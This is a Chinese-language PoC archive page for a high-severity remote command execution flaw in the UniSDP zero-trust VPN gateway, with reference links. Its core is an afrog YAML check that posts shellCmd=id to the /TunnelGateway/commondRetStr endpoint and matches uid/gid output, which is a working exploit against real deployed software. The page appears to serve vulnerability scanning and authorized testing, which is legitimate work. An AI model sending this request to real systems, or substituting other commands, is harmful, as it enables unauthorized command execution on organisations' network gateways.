---
title: 'unisdp-vpn-rce: UniSDP commondRetSt RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: UniSDP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/unisdp-vpn-rce.yaml
biupoc_url: https://poc.biu.life/ti/CqcOR6KgDOnNm5FBwUVtkXG_EowKncfyumBEkWQ1Nts9wGjKMpYUva45WEPszxE0nRnBR6Dzgcd2bIAguioP
references:
- https://www.saury.net/1603.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E8%81%94%E8%BD%AF%E5%AE%89%E7%95%8C-UniSDP-%E8%BD%AF%E4%BB%B6%E5%AE%9A%E4%B9%89%E8%BE%B9%E7%95%8C%E7%B3%BB%E7%BB%9F-commondRetSt-%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/xinyisleep/pocscan/blob/main/%E8%81%94%E8%BD%AF%20UniSDP%E8%BD%AF%E4%BB%B6%E5%AE%9A%E4%B9%89%E8%BE%B9%E7%95%8C%E7%B3%BB%E7%BB%9F%20commondRetStr%20%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9EDSO-06793.py
- https://stack.chaitin.com/techblog/detail/180
- https://www.saury.net/poc-navigation
---

# unisdp-vpn-rce: UniSDP commondRetSt RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CqcOR6KgDOnNm5FBwUVtkXG_EowKncfyumBEkWQ1Nts9wGjKMpYUva45WEPszxE0nRnBR6Dzgcd2bIAguioP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UniSDP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

联软安界UniSDP软件定义边界系统是基于零信任的下一代VPN，该系统2021.04.28版本中TunnelGateway某接口存在安全漏洞，漏洞允许攻击者将特制请求发送到服务器并远程命令执行。title="UniSSOView"

## PoC

```yaml
id: unisdp-vpn-rce

info:
  name: UniSDP commondRetSt RCE
  author: zan8in
  severity: high
  verified: true
  description: |
    联软安界UniSDP软件定义边界系统是基于零信任的下一代VPN，该系统2021.04.28版本中TunnelGateway某接口存在安全漏洞，漏洞允许攻击者将特制请求发送到服务器并远程命令执行。
    title="UniSSOView"

rules:
  r0:
    request:
      method: POST
      path: /TunnelGateway/commondRetStr
      body: shellCmd=id
    expression: response.status == 200 &&  "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_unisdp-vpn-rce-unisdp-commondretst-rce.yaml`](../../pocs/2025/2025_unisdp-vpn-rce-unisdp-commondretst-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/unisdp-vpn-rce.yaml
- https://www.saury.net/1603.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E8%81%94%E8%BD%AF%E5%AE%89%E7%95%8C-UniSDP-%E8%BD%AF%E4%BB%B6%E5%AE%9A%E4%B9%89%E8%BE%B9%E7%95%8C%E7%B3%BB%E7%BB%9F-commondRetSt-%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/xinyisleep/pocscan/blob/main/%E8%81%94%E8%BD%AF%20UniSDP%E8%BD%AF%E4%BB%B6%E5%AE%9A%E4%B9%89%E8%BE%B9%E7%95%8C%E7%B3%BB%E7%BB%9F%20commondRetStr%20%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9EDSO-06793.py
- https://stack.chaitin.com/techblog/detail/180
- https://www.saury.net/poc-navigation
